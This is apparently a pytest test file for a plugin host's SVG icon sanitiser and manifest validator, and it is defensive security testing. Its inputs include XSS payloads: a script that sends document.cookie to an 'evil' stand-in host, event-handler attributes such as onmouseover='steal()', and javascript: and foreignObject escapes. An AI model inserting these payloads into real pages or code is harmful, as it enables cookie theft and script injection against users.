"""What a plugin may put in the host's page, and what it may not.

A UI module runs inside the application, with the application's session. An
icon is inlined into the DOM. Both are code and markup written by somebody
else, and every test here is a way the host refuses to be careless with them.
"""
from __future__ import annotations

import pytest

from mpa_corpus import plugins, svg

BASE = {"id": "sheets", "contract": "1.0", "version": "2026-08-21.1"}


def manifest(**presentation) -> dict:
    return {**BASE, "presentation": presentation}


# --- the icon ----------------------------------------------------------------

def test_an_icon_keeps_its_drawing_and_loses_its_script():
    clean = svg.sanitize(
        '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24">'
        '<path d="M4 4h16" stroke="currentColor"/>'
        '<script>fetch("//evil/"+document.cookie)</script></svg>')

    assert 'd="M4 4h16"' in clean
    # `currentColor` is the whole reason an icon is inlined rather than served
    # as an image: it takes the host's colour and the host's theme.
    assert 'stroke="currentColor"' in clean
    assert "script" not in clean and "evil" not in clean


def test_an_event_handler_does_not_survive():
    clean = svg.sanitize('<svg viewBox="0 0 1 1"><path d="M0 0"'
                         ' onclick="alert(1)" onload="alert(2)"/></svg>')
    assert "onclick" not in clean and "onload" not in clean


@pytest.mark.parametrize("icon, why", [
    ('<svg viewBox="0 0 1 1"><image href="http://x/y.png"/></svg>', "fetches"),
    ('<svg viewBox="0 0 1 1"><foreignObject><b>x</b></foreignObject></svg>',
     "escapes into HTML"),
    ('<svg viewBox="0 0 1 1"><use href="http://x#y"/></svg>', "leaves the doc"),
    ('<svg viewBox="0 0 1 1"><set attributeName="href" to="javascript:1"/></svg>',
     "assigns after vetting"),
])
def test_the_ways_out_of_an_icon_are_all_closed(icon, why):
    """Each of these reaches outside the icon — at the network, at the DOM, or
    at an attribute this module has just finished checking. An allowlist is
    what makes the ones nobody thought of fail the same way."""
    with pytest.raises(svg.IconError):
        svg.sanitize(icon)


def test_an_icon_that_sanitises_to_nothing_is_refused_not_blanked():
    """Rendering the empty `<svg>` that is left would show a blank square and
    tell nobody anything — the author would look for a bug in their icon."""
    with pytest.raises(svg.IconError, match="not allowed"):
        svg.sanitize('<svg viewBox="0 0 1 1"><image href="x.png"/></svg>')


def test_an_icon_without_a_viewbox_is_refused():
    with pytest.raises(svg.IconError, match="scaled"):
        svg.sanitize('<svg><path d="M0 0"/></svg>')


def test_an_icon_may_not_be_an_attachment():
    with pytest.raises(svg.IconError, match="not an attachment"):
        svg.sanitize('<svg viewBox="0 0 1 1"><desc>'
                     + "x" * svg.MAX_BYTES + "</desc></svg>")


def test_an_unparseable_icon_is_refused_rather_than_guessed_at():
    with pytest.raises(svg.IconError, match="well-formed"):
        svg.sanitize('<svg viewBox="0 0 1 1"><path d="M0 0"></svg>')


# --- the module --------------------------------------------------------------

def test_a_module_written_against_another_host_is_refused_visibly():
    """It would import fine and then ask for something that is not there —
    which reads as a broken plugin rather than an incompatible one."""
    with pytest.raises(plugins.ManifestError, match="ui_sdk 9"):
        plugins.parse(manifest(ui={"module": "/ui.js", "ui_sdk": "9"}))


def test_a_module_at_another_origin_is_refused():
    """The host proxies the module precisely so the page has one origin, one
    credential and one place where a request for plugin code is decided."""
    with pytest.raises(plugins.ManifestError, match="under its own origin"):
        plugins.parse(manifest(
            ui={"module": "https://cdn.example.com/ui.js", "ui_sdk": "3"}))
    with pytest.raises(plugins.ManifestError, match="under its own origin"):
        plugins.parse(manifest(ui={"module": "//cdn.example.com/ui.js",
                                   "ui_sdk": "3"}))


def test_a_ui_block_with_nothing_to_load_is_refused():
    """The interface would list the plugin and then fail to open it."""
    with pytest.raises(plugins.ManifestError, match="no module"):
        plugins.parse(manifest(ui={"ui_sdk": "3"}))
    with pytest.raises(plugins.ManifestError, match="no ui_sdk"):
        plugins.parse(manifest(ui={"module": "/ui.js"}))


def test_a_module_path_is_normalised_and_the_styles_are_optional():
    parsed = plugins.parse(manifest(
        ui={"module": "dist/ui.js", "styles": "/dist/ui.css", "ui_sdk": "3.1"}))
    assert parsed.ui == {"module": "/dist/ui.js", "styles": "/dist/ui.css",
                         "ui_sdk": "3.1"}
    assert plugins.parse(manifest(ui={"module": "/ui.js", "ui_sdk": "3"})) \
        .ui.get("styles") is None


def test_a_plugin_without_a_ui_block_is_perfectly_normal():
    """Storage and analysis plugins contribute no interface at all."""
    assert plugins.parse(manifest()).ui == {}


# --- file types --------------------------------------------------------------

def test_a_file_type_carries_a_sanitised_icon_and_normalised_extensions():
    parsed = plugins.parse(manifest(file_types=[{
        "content_type": "application/vnd.ms-excel",
        "extensions": ["XLS", ".xlsx"],
        "icon": '<svg viewBox="0 0 24 24"><rect x="2" y="2" width="20"'
                ' height="20" onmouseover="steal()"/></svg>',
    }]))

    [entry] = parsed.file_types
    assert entry["extensions"] == (".xls", ".xlsx")
    assert "onmouseover" not in entry["icon"]
    assert "<rect" in entry["icon"]


def test_a_file_type_that_names_nothing_is_refused():
    with pytest.raises(plugins.ManifestError, match="names no content_type"):
        plugins.parse(manifest(file_types=[{"extensions": [".xls"]}]))


def test_a_refused_icon_refuses_the_manifest_that_carried_it():
    """Not "drop the icon and carry on": an icon the host would not render is a
    manifest the host did not understand, and enabling three quarters of a
    plugin is how a deployment ends up in a state nobody described."""
    with pytest.raises(plugins.ManifestError, match="icon for application/pdf"):
        plugins.parse(manifest(file_types=[
            {"content_type": "application/pdf",
             "icon": '<svg viewBox="0 0 1 1"><image href="x"/></svg>'}]))
